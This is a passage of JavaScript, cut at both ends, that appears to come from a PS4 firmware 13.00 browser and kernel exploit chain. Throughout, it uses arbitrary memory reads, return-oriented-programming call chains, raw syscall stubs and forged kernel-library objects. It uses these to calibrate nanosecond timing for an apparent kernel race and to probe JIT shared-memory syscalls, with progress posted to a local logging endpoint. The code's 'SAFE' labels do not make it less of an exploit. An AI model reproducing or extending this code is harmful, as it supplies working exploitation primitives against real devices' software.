return { proof: "HRT-NATIVE-MEMCMP-PACER-SAFE",
passed: false, stage: "unsupported-firmware" };
const target = p.read8(webkitBase.add32(GOT_MEMCMP));
if (!(target.hi > 0 && target.hi < 0x10000
&& target.low !== 0 && (target.low & 0xf) === 0))
return { proof: "HRT-NATIVE-MEMCMP-PACER-SAFE",
passed: false, stage: "target-pointer",
target: target.toString() };
const observed = [];
let signatureMatches = true;
for (let i = 0; i < SIG.length; i++) {
const w = p.read4(target.add32(i * 4)) >>> 0;
observed.push(w.toString(16).padStart(8, "0"));
if (w !== (SIG[i] >>> 0)) signatureMatches = false;
}
if (!signatureMatches)
return { proof: "HRT-NATIVE-MEMCMP-PACER-SAFE",
passed: false, stage: "signature",
target: target.toString(), observed: observed };
if (!memcmpPaceCtx)
memcmpPaceCtx = makeCtx("native-memcmp-pacer", 0x40000);
if (!memcmpPaceA || !memcmpPaceB) {
memcmpPaceA = alloc(BYTES);
memcmpPaceB = alloc(BYTES);
}
if (!memcmpPaceCtx || eq(memcmpPaceA.addr, memcmpPaceB.addr))
return { proof: "HRT-NATIVE-MEMCMP-PACER-SAFE",
passed: false, stage: "buffers" };
memcmpPaceA.u8.fill(0x5a);
memcmpPaceB.u8.fill(0x5a);
const warm = callAddr(target, memcmpPaceA.addr,
memcmpPaceB.addr, BYTES).i32;
if (warm !== 0)
return { proof: "HRT-NATIVE-MEMCMP-PACER-SAFE",
passed: false, stage: "warmup", rc: warm };
const readNs = function (ts) {
const lo = ts.dv.getUint32(0, true) >>> 0;
const hi = ts.dv.getInt32(4, true);
const ns = ts.dv.getUint32(8, true) >>> 0;
if (hi < 0 || ns >= 1000000000) return NaN;
return (hi * 4294967296 + lo) * 1000000000 + ns;
};
const run = function (n) {
const t0 = alloc(0x10), t1 = alloc(0x10);
const rc0 = alloc(8), rc1 = alloc(8), sink = alloc(8);
t0.u8.fill(0); t1.u8.fill(0);
rc0.u8.fill(0); rc1.u8.fill(0); sink.u8.fill(0xff);
let b = chain(memcmpPaceCtx)
.args([CLOCK_MONOTONIC, t0.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(rc0.addr);
for (let i = 0; i < n; i++) {
b = b.args([memcmpPaceA.addr, memcmpPaceB.addr, BYTES])
.call(target).saveRax(sink.addr);
}
b = b.args([CLOCK_MONOTONIC, t1.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(rc1.addr);
const done = b.end();
fireCtx(memcmpPaceCtx, done.insts, done.targetIdx);
const a = readNs(t0), z = readNs(t1);
const r0 = rc0.dv.getInt32(0, true);
const r1 = rc1.dv.getInt32(0, true);
const sr = sink.dv.getInt32(0, true);
return { ok: r0 === 0 && r1 === 0 && (n === 0 || sr === 0)
&& Number.isFinite(a)
&& Number.isFinite(z) && z >= a,
rc: [r0, r1], sink: sr, elapsedNs: z - a };
};
const rawBaseline = [], rawPaced = [];
for (let i = 0; i < trials; i++) {
let a, z;
if (i & 1) {
z = run(count); a = run(0);
} else {
a = run(0); z = run(count);
}
if (!a.ok || !z.ok)
return { proof: "HRT-NATIVE-MEMCMP-PACER-SAFE",
passed: false, stage: "trial-" + i,
baseline: a, paced: z };
rawBaseline.push(a.elapsedNs);
rawPaced.push(z.elapsedNs);
}
const baseline = rawBaseline.slice().sort(function (a, b) {
return a - b;
});
const paced = rawPaced.slice().sort(function (a, b) {
return a - b;
});
const mid = (trials / 2) | 0;
const baseP50 = baseline[mid], paceP50 = paced[mid];
const net = paceP50 - baseP50;
const nsPerCall = net / count;
const estimated = nsPerCall > 0
? Math.round(Math.max(0, 410000 - baseP50) / nsPerCall)
: 0;
const spread = paced[trials - 1] - paced[0];
const everyPaceInGate = rawPaced.every(function (v) {
return v >= 405000 && v <= 415000;
});
return {
proof: "HRT-NATIVE-MEMCMP-PACER-SAFE", firmware: key,
destructiveWorkAttempted: false,
noHrtObject: true, noSignal: true,
passed: nsPerCall > 0,
readyForPhase: nsPerCall > 0 && everyPaceInGate
&& spread <= 4000,
trials: trials, calls: count, bytesPerCall: BYTES,
target: target.toString(), signatureMatches: true,
rawBaselineNs: rawBaseline, rawPacedNs: rawPaced,
rawNetNs: rawPaced.map(function (v, i) {
return v - rawBaseline[i];
}),
baselineNs: { min: baseline[0], p50: baseP50,
max: baseline[trials - 1] },
pacedNs: { min: paced[0], p50: paceP50,
max: paced[trials - 1] },
netP50Ns: net, nsPerCall: nsPerCall,
estimatedCallsFor410us: estimated,
pacedSpreadNs: spread,
everyPaceIn405to415us: everyPaceInGate,
spreadWithin4us: spread <= 4000,
fitsContext: estimated >= 1 && estimated <= 2048
};
};
const ensurePausePacer = function () {
if (!pausePaceCtx)
pausePaceCtx = makeCtx("native-pause-pacer", 0x8000);
if (!pauseFakeThread) pauseFakeThread = alloc(0x200);
if (!pauseFakeMutex) pauseFakeMutex = alloc(0x80);
if (!pauseInvalidTs) pauseInvalidTs = alloc(0x10);
return !!pausePaceCtx && !!pauseFakeThread
&& !!pauseFakeMutex && !!pauseInvalidTs;
};
const pauseStaticGate = function () {
if (!(off.k_pause_mutex_internal >= 0)
|| !(off.k_smp_flag >= 0))
return { passed: false, stage: "unsupported-firmware" };
const target = libkernelBase.add32(
off.k_pause_mutex_internal);
const skipRel32 = [0xad, 0x13c, 0x245, 0x2e1, 0x2fb];
let hash = 0x811c9dc5 >>> 0;
for (let i = 0; i < 0x300; i += 4) {
const w = p.read4(target.add32(i)) >>> 0;
for (let j = 0; j < 4; j++) {
const at = i + j;
let x = (w >>> (j * 8)) & 0xff;
for (let z = 0; z < skipRel32.length; z++) {
if (at >= skipRel32[z]
&& at < skipRel32[z] + 4) x = 0;
}
hash = Math.imul((hash ^ x) >>> 0,
0x01000193) >>> 0;
}
}
const smp = p.read4(libkernelBase.add32(off.k_smp_flag)) >>> 0;
return {
passed: hash === 0x31ab7f93 && smp === 1,
stage: hash !== 0x31ab7f93 ? "function-signature"
: (smp !== 1 ? "smp-gate" : null),
target: target, targetText: target.toString(),
normalizedFnv1a: "0x" + hash.toString(16),
expectedFnv1a: "0x31ab7f93", smpFlag: smp
};
};
const hrtNativePausePacerProof = function (count, trials) {
const CLOCK_MONOTONIC = 4, MAX_COUNT = 262144;
count = count === undefined ? 4096 : (count | 0);
trials = trials === undefined ? 7 : (trials | 0);
if (count < 0 || count > MAX_COUNT)
return { proof: "HRT-NATIVE-PAUSE-PACER-SAFE",
passed: false,
error: "count must be 0..262144" };
if (trials < 3 || trials > 9)
return { proof: "HRT-NATIVE-PAUSE-PACER-SAFE",
passed: false,
error: "trials must be 3..9" };
const gate = pauseStaticGate();
if (!gate.passed)
return { proof: "HRT-NATIVE-PAUSE-PACER-SAFE",
passed: false, stage: gate.stage,
gate: gate };
if (!ensurePausePacer())
return { proof: "HRT-NATIVE-PAUSE-PACER-SAFE",
passed: false, stage: "buffers" };
const readNs = function (ts) {
const lo = ts.dv.getUint32(0, true) >>> 0;
const hi = ts.dv.getInt32(4, true);
const ns = ts.dv.getUint32(8, true) >>> 0;
if (hi < 0 || ns >= 1000000000) return NaN;
return (hi * 4294967296 + lo) * 1000000000 + ns;
};
const snapshot = function (rec) {
return Array.prototype.slice.call(rec.u8);
};
const firstDiff = function (rec, before) {
for (let i = 0; i < before.length; i++)
if (rec.u8[i] !== before[i]) return i;
return -1;
};
const initObjects = function (n) {
pauseFakeThread.u8.fill(0);
pauseFakeMutex.u8.fill(0);
pauseInvalidTs.u8.fill(0);
pauseFakeThread.dv.setUint32(0, 0x13520001, true);
put(pauseFakeThread.dv, 0x1a8,
pauseFakeThread.addr.add32(0x180));
put(pauseFakeThread.dv, 0x1b8,
pauseFakeThread.addr.add32(0x188));
pauseFakeMutex.dv.setUint32(0x00, 1, true);
pauseFakeMutex.dv.setUint32(0x04, 0, true);
put(pauseFakeMutex.dv, 0x28, new int64(0, 0));
pauseFakeMutex.dv.setUint32(0x34, n >>> 0, true);
pauseFakeMutex.dv.setUint32(0x38, 0, true);
pauseFakeMutex.dv.setUint32(0x3c, 0, true);
put(pauseFakeMutex.dv, 0x40, new int64(0, 0));
put(pauseFakeMutex.dv, 0x48, new int64(0, 0));
put(pauseInvalidTs.dv, 0x00, new int64(0, 0));
put(pauseInvalidTs.dv, 0x08,
new int64(1000000000, 0));
};
const run = function (n) {
initObjects(n);
const threadBefore = snapshot(pauseFakeThread);
const mutexBefore = snapshot(pauseFakeMutex);
const tsBefore = snapshot(pauseInvalidTs);
const t0 = alloc(0x10), t1 = alloc(0x10);
const rc0 = alloc(8), rcFn = alloc(8), rc1 = alloc(8);
t0.u8.fill(0); t1.u8.fill(0);
rc0.u8.fill(0); rcFn.u8.fill(0xff); rc1.u8.fill(0);
const b = chain(pausePaceCtx)
.args([CLOCK_MONOTONIC, t0.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(rc0.addr)
.args([pauseFakeThread.addr, pauseFakeMutex.addr,
pauseInvalidTs.addr, 0])
.call(gate.target)
.saveRax(rcFn.addr)
.args([CLOCK_MONOTONIC, t1.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(rc1.addr);
const done = b.end();
fireCtx(pausePaceCtx, done.insts, done.targetIdx);
const a = readNs(t0), z = readNs(t1);
const r0 = rc0.dv.getInt32(0, true);
const rf = rcFn.dv.getInt32(0, true);
const r1 = rc1.dv.getInt32(0, true);
const td = firstDiff(pauseFakeThread, threadBefore);
const md = firstDiff(pauseFakeMutex, mutexBefore);
const sd = firstDiff(pauseInvalidTs, tsBefore);
const unchanged = td < 0 && md < 0 && sd < 0;
return {
ok: r0 === 0 && rf === 22 && r1 === 0
&& unchanged && Number.isFinite(a)
&& Number.isFinite(z) && z >= a,
clockRc: [r0, r1], directError: rf,
buffersUnchanged: unchanged,
firstDiff: { thread: td, mutex: md, timespec: sd },
elapsedNs: z - a
};
};
if (count === 0) {
const raw = [];
for (let i = 0; i < trials; i++) {
const z = run(0);
if (!z.ok)
return { proof: "HRT-NATIVE-PAUSE-PACER-SAFE",
passed: false, stage: "zero-path-" + i,
gate: gate, detail: z };
raw.push(z.elapsedNs);
}
return {
proof: "HRT-NATIVE-PAUSE-PACER-SAFE", firmware: key,
destructiveWorkAttempted: false,
noHrtObject: true, noSignal: true, syscallFreeBurn: true,
passed: true, pathProofPassed: true,
readyForPhase: false, pauses: 0, trials: trials,
directError: 22, buffersUnchanged: true,
rawElapsedNs: raw, gate: gate
};
}
const warm = run(count);
if (!warm.ok)
return { proof: "HRT-NATIVE-PAUSE-PACER-SAFE",
passed: false, stage: "warmup",
gate: gate, detail: warm };
if (warm.elapsedNs > 5000000)
return { proof: "HRT-NATIVE-PAUSE-PACER-SAFE",
passed: false, stage: "warmup-over-5ms",
gate: gate, detail: warm };
const rawBaseline = [], rawPaced = [];
for (let i = 0; i < trials; i++) {
let a, z;
if (i & 1) {
z = run(count); a = run(0);
} else {
a = run(0); z = run(count);
}
if (!a.ok || !z.ok)
return { proof: "HRT-NATIVE-PAUSE-PACER-SAFE",
passed: false, stage: "trial-" + i,
gate: gate, baseline: a, paced: z };
rawBaseline.push(a.elapsedNs);
rawPaced.push(z.elapsedNs);
}
const baseline = rawBaseline.slice().sort(function (a, b) {
return a - b;
});
const paced = rawPaced.slice().sort(function (a, b) {
return a - b;
});
const mid = (trials / 2) | 0;
const baseP50 = baseline[mid], paceP50 = paced[mid];
const net = paceP50 - baseP50;
const nsPerPause = net / count;
const estimated = nsPerPause > 0
? Math.round(Math.max(0, 410000 - baseP50) / nsPerPause)
: 0;
const estimatedNs = estimated * nsPerPause + baseP50;
const spread = paced[trials - 1] - paced[0];
const everyPaceInGate = rawPaced.every(function (v) {
return v >= 405000 && v <= 415000;
});
const predictionSafe = estimated >= 1
&& estimated <= MAX_COUNT && estimatedNs <= 1000000;
return {
proof: "HRT-NATIVE-PAUSE-PACER-SAFE", firmware: key,
destructiveWorkAttempted: false,
noHrtObject: true, noSignal: true, syscallFreeBurn: true,
passed: nsPerPause > 0 && predictionSafe,
pathProofPassed: true,
readyForPhase: nsPerPause > 0 && everyPaceInGate
&& spread <= 4000,
trials: trials, pauses: count, directError: 22,
buffersUnchanged: true, warmupNs: warm.elapsedNs,
rawBaselineNs: rawBaseline, rawPacedNs: rawPaced,
rawNetNs: rawPaced.map(function (v, i) {
return v - rawBaseline[i];
}),
baselineNs: { min: baseline[0], p50: baseP50,
max: baseline[trials - 1] },
pacedNs: { min: paced[0], p50: paceP50,
max: paced[trials - 1] },
netP50Ns: net, nsPerPause: nsPerPause,
estimatedPausesFor410us: estimated,
estimatedDurationNs: estimatedNs,
pacedSpreadNs: spread,
everyPaceIn405to415us: everyPaceInGate,
spreadWithin4us: spread <= 4000,
predictionWithinOneMs: predictionSafe,
gate: gate
};
};
const hrtPinnedPacerProof = function (count) {
const CPU_LEVEL_WHICH = 3, CPU_WHICH_TID = 1;
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const saved = alloc(0x10), one = alloc(0x10);
saved.u8.fill(0); one.u8.fill(0);
const getRc = sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, saved.addr).i32;
if (getRc !== 0)
return { proof: "HRT-PINNED-PACER-SAFE", passed: false,
stage: "get-affinity", rc: getRc };
let core = -1;
for (let w = 3; w >= 0 && core < 0; w--) {
const bits = saved.dv.getUint32(w * 4, true) >>> 0;
for (let b = 31; b >= 0; b--) {
if (bits & (1 << b)) { core = w * 32 + b; break; }
}
}
if (core < 0)
return { proof: "HRT-PINNED-PACER-SAFE", passed: false,
stage: "empty-affinity" };
one.dv.setUint32(((core / 32) | 0) * 4,
(1 << (core & 31)) >>> 0, true);
const setRc = sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, one.addr).i32;
if (setRc !== 0)
return { proof: "HRT-PINNED-PACER-SAFE", passed: false,
stage: "set-affinity", rc: setRc, core: core };
let inner = null, restoreRc = -999;
try {
inner = hrtNativePacerProof(count);
} finally {
restoreRc = sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, saved.addr).i32;
}
return {
proof: "HRT-PINNED-PACER-SAFE", firmware: key,
destructiveWorkAttempted: false,
passed: !!inner && inner.passed && restoreRc === 0,
core: core, setAffinity: setRc,
restoreAffinity: restoreRc,
calibration: inner
};
};
const hrtRealtimePacerProof = function (count, core, mode, trials) {
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
mode = mode === "ret" ? "ret"
: (mode === "memcmp" ? "memcmp"
: (mode === "pause" ? "pause" : "syscall"));
trials = trials === undefined ? 7 : (trials | 0);
count = count === undefined
? (mode === "ret" ? 60000
: (mode === "memcmp" ? 128
: (mode === "pause" ? 4096 : 665))) : (count | 0);
core = core === undefined ? 5 : (core | 0);
if ((mode === "syscall" && (count < 1 || count > 760))
|| (mode === "ret"
&& (count < 2 || count > 120000 || (count & 1)))
|| (mode === "memcmp"
&& (count < 1 || count > 2048))
|| (mode === "pause"
&& (count < 0 || count > 262144)))
return { proof: "HRT-REALTIME-PACER-SAFE", passed: false,
error: mode === "ret"
? "ret count must be even and 2..120000"
: (mode === "memcmp"
? "memcmp count must be 1..2048"
: (mode === "pause"
? "pause count must be 0..262144"
: "count must be 1..760")) };
if (core < 0 || core >= 128)
return { proof: "HRT-REALTIME-PACER-SAFE", passed: false,
error: "core must be 0..127" };
if ((mode === "ret" || mode === "memcmp" || mode === "pause")
&& (trials < 3 || trials > 9))
return { proof: "HRT-REALTIME-PACER-SAFE", passed: false,
error: "trials must be 3..9" };
let modePreflight = null;
if (mode === "pause") {
if (!ensurePausePacer())
return { proof: "HRT-REALTIME-PACER-SAFE",
passed: false, stage: "pause-buffers" };
modePreflight = pauseStaticGate();
if (!modePreflight.passed)
return { proof: "HRT-REALTIME-PACER-SAFE",
passed: false, stage: modePreflight.stage,
preflight: modePreflight };
}
const savedMask = alloc(0x10), oneMask = alloc(0x10);
const checkMask = alloc(0x10), savedPrio = alloc(8);
const workPrio = alloc(8), checkPrio = alloc(8);
savedMask.u8.fill(0); oneMask.u8.fill(0);
checkMask.u8.fill(0); savedPrio.u8.fill(0);
workPrio.u8.fill(0); checkPrio.u8.fill(0);
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const bytesEqual = function (a, b, n) {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
};
const bytesHex = function (a, n) {
let s = "";
for (let i = 0; i < n; i++)
s += (a.u8[i] < 16 ? "0" : "") + a.u8[i].toString(16);
return s;
};
const callRc = function (fn) {
try {
const rc = fn() | 0;
return { rc: rc, errno: rc === -1 ? getErrno() : 0 };
} catch (e) {
return { rc: -999, errno: 0,
error: (e && e.message) ? e.message : String(e) };
}
};
const getAffinity = function (dst) {
dst.u8.fill(0);
return callRc(function () {
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr).i32;
});
};
const setAffinity = function (src) {
return callRc(function () {
return sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr).i32;
});
};
const getPriority = function (dst) {
dst.u8.fill(0);
return callRc(function () {
return sc(SYS.rtprio_thread, RTP_LOOKUP,
0, dst.addr).i32;
});
};
const setPriority = function (src) {
return callRc(function () {
return sc(SYS.rtprio_thread, RTP_SET,
0, src.addr).i32;
});
};
const savedAffinityRead = getAffinity(savedMask);
const savedPriorityRead = getPriority(savedPrio);
if (savedAffinityRead.rc !== 0 || savedPriorityRead.rc !== 0)
return { proof: "HRT-REALTIME-PACER-SAFE", passed: false,
stage: "save-attributes",
affinity: savedAffinityRead,
priority: savedPriorityRead };
let anyCore = false;
for (let i = 0; i < 16; i++) anyCore = anyCore || savedMask.u8[i] !== 0;
const coreAllowed = !!(savedMask.u8[(core / 8) | 0]
& (1 << (core & 7)));
if (!anyCore || !coreAllowed)
return { proof: "HRT-REALTIME-PACER-SAFE", passed: false,
stage: anyCore ? "core-not-in-saved-mask" : "empty-affinity",
core: core, savedMask: bytesHex(savedMask, 16) };
oneMask.u8[(core / 8) | 0] = 1 << (core & 7);
workPrio.dv.setUint16(0, RTP_PRIO_REALTIME, true);
workPrio.dv.setUint16(2, RTP, true);
let setAffinityResult = null, setPriorityResult = null;
let requestedReadback = null, stage = null;
let calibration = null, innerError = null;
let restoreAffinity = null, restorePriority = null;
let retryAffinity = null, retryPriority = null;
let finalReadback = null;
try {
setAffinityResult = setAffinity(oneMask);
if (setAffinityResult.rc !== 0) {
stage = "set-affinity";
} else {
setPriorityResult = setPriority(workPrio);
if (setPriorityResult.rc !== 0)
stage = "set-priority";
}
if (!stage) {
const ar = getAffinity(checkMask);
const pr = getPriority(checkPrio);
requestedReadback = {
affinity: ar, priority: pr,
affinityMatches: ar.rc === 0
&& bytesEqual(checkMask, oneMask, 16),
priorityMatches: pr.rc === 0
&& bytesEqual(checkPrio, workPrio, 4),
mask: bytesHex(checkMask, 16),
rtprio: bytesHex(checkPrio, 4)
};
if (requestedReadback.affinityMatches
&& requestedReadback.priorityMatches)
calibration = mode === "ret"
? hrtNativeRetPacerProof(count, trials)
: (mode === "memcmp"
? hrtNativeMemcmpPacerProof(count, trials)
: (mode === "pause"
? hrtNativePausePacerProof(count, trials)
: hrtNativePacerProof(count)));
else
stage = "verify-requested-attributes";
}
} catch (e) {
stage = "inner-exception";
innerError = (e && e.message) ? e.message : String(e);
} finally {
restoreAffinity = setAffinity(savedMask);
restorePriority = setPriority(savedPrio);
}
const verifyRestored = function () {
const ar = getAffinity(checkMask);
const pr = getPriority(checkPrio);
return {
affinity: ar, priority: pr,
affinityMatches: ar.rc === 0
&& bytesEqual(checkMask, savedMask, 16),
priorityMatches: pr.rc === 0
&& bytesEqual(checkPrio, savedPrio, 4),
mask: bytesHex(checkMask, 16),
rtprio: bytesHex(checkPrio, 4)
};
};
finalReadback = verifyRestored();
if (restoreAffinity.rc !== 0 || !finalReadback.affinityMatches)
retryAffinity = setAffinity(savedMask);
if (restorePriority.rc !== 0 || !finalReadback.priorityMatches)
retryPriority = setPriority(savedPrio);
if (retryAffinity || retryPriority)
finalReadback = verifyRestored();
const restored = finalReadback.affinityMatches
&& finalReadback.priorityMatches;
const requested = !!requestedReadback
&& requestedReadback.affinityMatches
&& requestedReadback.priorityMatches;
if (!restored) stage = "restore-attributes";
else if (!stage && (!calibration || !calibration.passed))
stage = "calibration";
return {
proof: "HRT-REALTIME-PACER-SAFE", firmware: key,
destructiveWorkAttempted: false,
schedulingMutated: true,
passed: !!calibration && calibration.passed
&& requested && restored && !innerError,
strictTimingReady: !!calibration
&& calibration.readyForPhase === true,
stage: stage,
core: core, mode: mode, requestedCount: count,
requestedTrials: trials,
preflight: modePreflight,
saved: { mask: bytesHex(savedMask, 16),
rtprio: bytesHex(savedPrio, 4) },
setAffinity: setAffinityResult,
setPriority: setPriorityResult,
requestedReadback: requestedReadback,
calibration: calibration,
innerError: innerError,
restoreAffinity: restoreAffinity,
restorePriority: restorePriority,
retryAffinity: retryAffinity,
retryPriority: retryPriority,
restorationVerified: restored,
finalReadback: finalReadback
};
};
const hrtRealtimeRetPacerProof = function (count, core, trials) {
return hrtRealtimePacerProof(count, core, "ret", trials);
};
const hrtRealtimeMemcmpPacerProof = function (count, core, trials) {
return hrtRealtimePacerProof(count, core, "memcmp", trials);
};
const hrtRealtimePausePacerProof = function (count, core, trials) {
return hrtRealtimePacerProof(count, core, "pause", trials);
};
let jitTscPacerActive = false;
let jitTscPacerUnknown = false;
let jitCreateCloseActive = false;
let jitCreateCloseVerified = false;
const JIT_CREATE_GUARD_KEY = "zrm.jit-create-guard.v37";
const JIT_CREATE_POWER_CYCLE_ACK = "POWER-CYCLE-CONFIRMED";
const jitCreateGuardRead = function () {
try {
const raw = localStorage.getItem(JIT_CREATE_GUARD_KEY);
let value = null, parseError = null;
if (raw !== null) try { value = JSON.parse(raw); }
catch (e) {
parseError = (e && e.message)
? e.message : String(e);
}
return { ok: true, present: raw !== null,
raw: raw, value: value, parseError: parseError };
} catch (e) {
return { ok: false, present: true, raw: null,
value: null,
error: (e && e.message) ? e.message : String(e) };
}
};
const jitCreateGuardWrite = function (value) {
try {
const raw = JSON.stringify(value);
localStorage.setItem(JIT_CREATE_GUARD_KEY, raw);
const got = localStorage.getItem(JIT_CREATE_GUARD_KEY);
return { ok: got === raw, raw: got };
} catch (e) {
return { ok: false,
error: (e && e.message) ? e.message : String(e) };
}
};
const jitCreateGuardRemove = function () {
try {
localStorage.removeItem(JIT_CREATE_GUARD_KEY);
const got = localStorage.getItem(JIT_CREATE_GUARD_KEY);
return { ok: got === null, raw: got };
} catch (e) {
return { ok: false,
error: (e && e.message) ? e.message : String(e) };
}
};
const jitCreateTxnStatus = function () {
const guard = jitCreateGuardRead();
return { proof: "JIT-CREATE-GUARD-STATUS",
firmware: key, key: JIT_CREATE_GUARD_KEY,
guard: guard,
createCloseActive: jitCreateCloseActive,
preflightVerifiedThisPage: jitCreateCloseVerified,
fullProofAllowed: guard.ok && !guard.present
&& jitCreateCloseVerified
&& !jitCreateCloseActive && !jitTscPacerActive };
};
const jitCreatePowerCycleClear = function (acknowledgement) {
if (acknowledgement !== JIT_CREATE_POWER_CYCLE_ACK)
return { proof: "JIT-CREATE-GUARD-CLEAR",
passed: false, stage: "explicit-ack-required",
expected: JIT_CREATE_POWER_CYCLE_ACK,
guard: jitCreateGuardRead() };
if (jitCreateCloseActive || jitTscPacerActive)
return { proof: "JIT-CREATE-GUARD-CLEAR",
passed: false, stage: "transaction-active",
guard: jitCreateGuardRead() };
jitCreateCloseVerified = false;
const before = jitCreateGuardRead();
const cleared = jitCreateGuardRemove();
const out = { proof: "JIT-CREATE-GUARD-CLEAR",
operatorConfirmedPhysicalPowerCycle: true,
priorGuard: before, clear: cleared,
passed: cleared.ok };
mark("JIT-CREATE-GUARD-CLEAR", "passed=" + out.passed
+ " operator-power-cycle-ack=true");
return out;
};
const jitCreateCheckpoint = function (tag, detail) {
return new Promise(function (resolve) {
let settled = false;
const done = function (ok, status, error) {
if (settled) return;
settled = true;
resolve({ ok: ok, status: status | 0,
error: error || null });
};
try {
const x = new XMLHttpRequest();
x.open("POST", "/t", true);
x.timeout = 5000;
x.setRequestHeader("Content-Type",
"application/x-www-form-urlencoded");
x.onreadystatechange = function () {
if (x.readyState === 4)
done(x.status === 200, x.status,
x.status === 200 ? null : "http-status");
};
x.onerror = function () { done(false, 0, "network"); };
x.ontimeout = function () { done(false, 0, "timeout"); };
x.send("PS4-S4Q&tag=" + encodeURIComponent(tag)
+ "&detail=" + encodeURIComponent(String(detail)));
} catch (e) {
done(false, 0, (e && e.message)
? e.message : String(e));
}
});
};
const jitCreateCloseProof = async function () {
const PAGE_SIZE = 0x4000;
const PROT_MAX = 7;
const result = {
proof: "JIT-CREATE-CLOSE-SAFE", firmware: key,
noAlias: true, noMmap: true, noExecute: true,
kernelRaceAttempted: false, kernelWriteAttempted: false,
kernelSyscallEntered: false,
create: null, close: null, checkpoint: {},
cleanupVerified: false, cleanupDeferred: false,
pageReloadRequired: false, powerCycleRequired: false,
preflightVerifiedThisPage: false,
passed: false, stage: null, error: null
};
const reject = function (stage, detail) {
result.stage = stage;
if (detail !== undefined) result.error = detail;
return result;
};
const callReport = function (v) {
const lo = v.lo >>> 0, hi = v.hi >>> 0;
return { lo: lo, hi: hi,
hex: "0x" + hi.toString(16).padStart(8, "0")
+ lo.toString(16).padStart(8, "0"),
i32: v.i32 | 0 };
};
const exactStub = function (num) {
try {
const rva = stubRva.get(num);
if (rva === undefined) return false;
const expected = [0x48,0xc7,0xc0,
num & 0xff, (num >>> 8) & 0xff,
(num >>> 16) & 0xff, (num >>> 24) & 0xff,
0x49,0x89,0xca,0x0f,0x05,0x72,0x01,0xc3];
const addr = libkernelBase.add32(rva);
for (let i = 0; i < expected.length; i++)
if ((p.read1(addr.add32(i)) & 0xff)
!== expected[i])
return false;
return true;
} catch (_) { return false; }
};
const readErrno = function () {
try {
const ep = callAddr(
libkernelBase.add32(off.k__error));
return { ok: true,
value: p.read4(new int64(ep.lo, ep.hi)) | 0 };
} catch (e) {
return { ok: false, value: null,
error: (e && e.message)
? e.message : String(e) };
}
};
if (key !== "13.00") return reject("fw13.00-only");
const existing = jitCreateGuardRead();
result.guardBefore = existing;
if (!existing.ok || existing.present) {
result.cleanupDeferred = true;
result.pageReloadRequired = true;
result.powerCycleRequired = true;
return reject("unresolved-persistent-guard");
}
if (jitCreateCloseActive || jitTscPacerActive
|| hrtPinnedPhaseActive || hrtA4TransactionActive
|| hrtWorkerPausePathActive)
return reject("timing-transaction-active");
if (jitTscPacerUnknown || hrtWorkerPauseUnknown
|| hrtPinnedPhaseUnknown || hrtDeferredState
|| hrtDeferredKqs.length || hrtDeferredFds.length) {
result.cleanupDeferred = true;
result.pageReloadRequired = true;
result.powerCycleRequired = true;
return reject("deferred-state-present");
}
if (!exactStub(SYS9.jitshm_create)
|| !exactStub(SYS.close))
return reject("syscall-stub-signature");
const nonce = Date.now().toString(16) + "-"
+ Math.floor(Math.random() * 0x100000000)
.toString(16).padStart(8, "0");
let guardValue = { version: 37, nonce: nonce,
firmware: key, stage: "checkpoint-pending",
syscallEntered: false, cleanupVerified: false,
timestampMs: Date.now() };
let persisted = jitCreateGuardWrite(guardValue);
result.guardArmed = persisted;
if (!persisted.ok) {
jitCreateGuardRemove();
return reject("persistent-guard-write");
}
const enterAck = await jitCreateCheckpoint(
"JIT-CREATE-DIAG-ENTER",
"v37 nonce=" + nonce
+ " size=0x4000 maxprot=7 stub=verified");
result.checkpoint.enter = enterAck;
if (!enterAck.ok) {
const cleared = jitCreateGuardRemove();
result.guardClear = cleared;
return reject("pre-create-checkpoint-ack");
}
guardValue.stage = "create-enter";
guardValue.syscallEntered = true;
persisted = jitCreateGuardWrite(guardValue);
if (!persisted.ok) {
jitCreateGuardRemove();
return reject("persistent-enter-write");
}
let fd = -1, createReturned = false;
let closeAttempted = false, closeReturned = false;
let createFailed = false, fdShapeValid = false;
jitCreateCloseActive = true;
jitCreateCloseVerified = false;
try {
result.kernelSyscallEntered = true;
const created = sc(SYS9.jitshm_create,
0, PAGE_SIZE, PROT_MAX);
createReturned = true;
result.create = { returned: true,
value: callReport(created), errno: null };
post("JIT-CREATE-DIAG-CREATE-RETURN",
"v37 nonce=" + nonce + " raw="
+ result.create.value.hex);
createFailed = (created.lo >>> 0) === 0xffffffff
&& (created.hi >>> 0) === 0xffffffff;
if (createFailed) {
result.create.errno = readErrno();
result.cleanupVerified = true;
result.stage = "create-refused";
} else {
fd = created.i32 | 0;
fdShapeValid = (created.hi >>> 0) === 0
&& fd >= 0;
guardValue.stage = "close-enter";
guardValue.createReturn = callReport(created);
jitCreateGuardWrite(guardValue);
post("JIT-CREATE-DIAG-CLOSE-ENTER",
"v37 nonce=" + nonce + " fd=" + fd);
closeAttempted = true;
const closed = sc(SYS.close, fd);
closeReturned = true;
result.close = { attempted: true, returned: true,
value: callReport(closed), errno: null };
post("JIT-CREATE-DIAG-CLOSE-RETURN",
"v37 nonce=" + nonce + " raw="
+ result.close.value.hex);
if (closed.i32 === -1)
result.close.errno = readErrno();
result.cleanupVerified = closed.i32 === 0;
result.stage = result.cleanupVerified
? (fdShapeValid ? "clean" : "bad-fd-shape")
: "close-failed";
}
} catch (e) {
result.error = (e && e.message)
? e.message : String(e);
if (!result.stage) result.stage = createReturned
? (closeAttempted ? "close-did-not-return"
: "post-create-exception")
: "create-did-not-return";
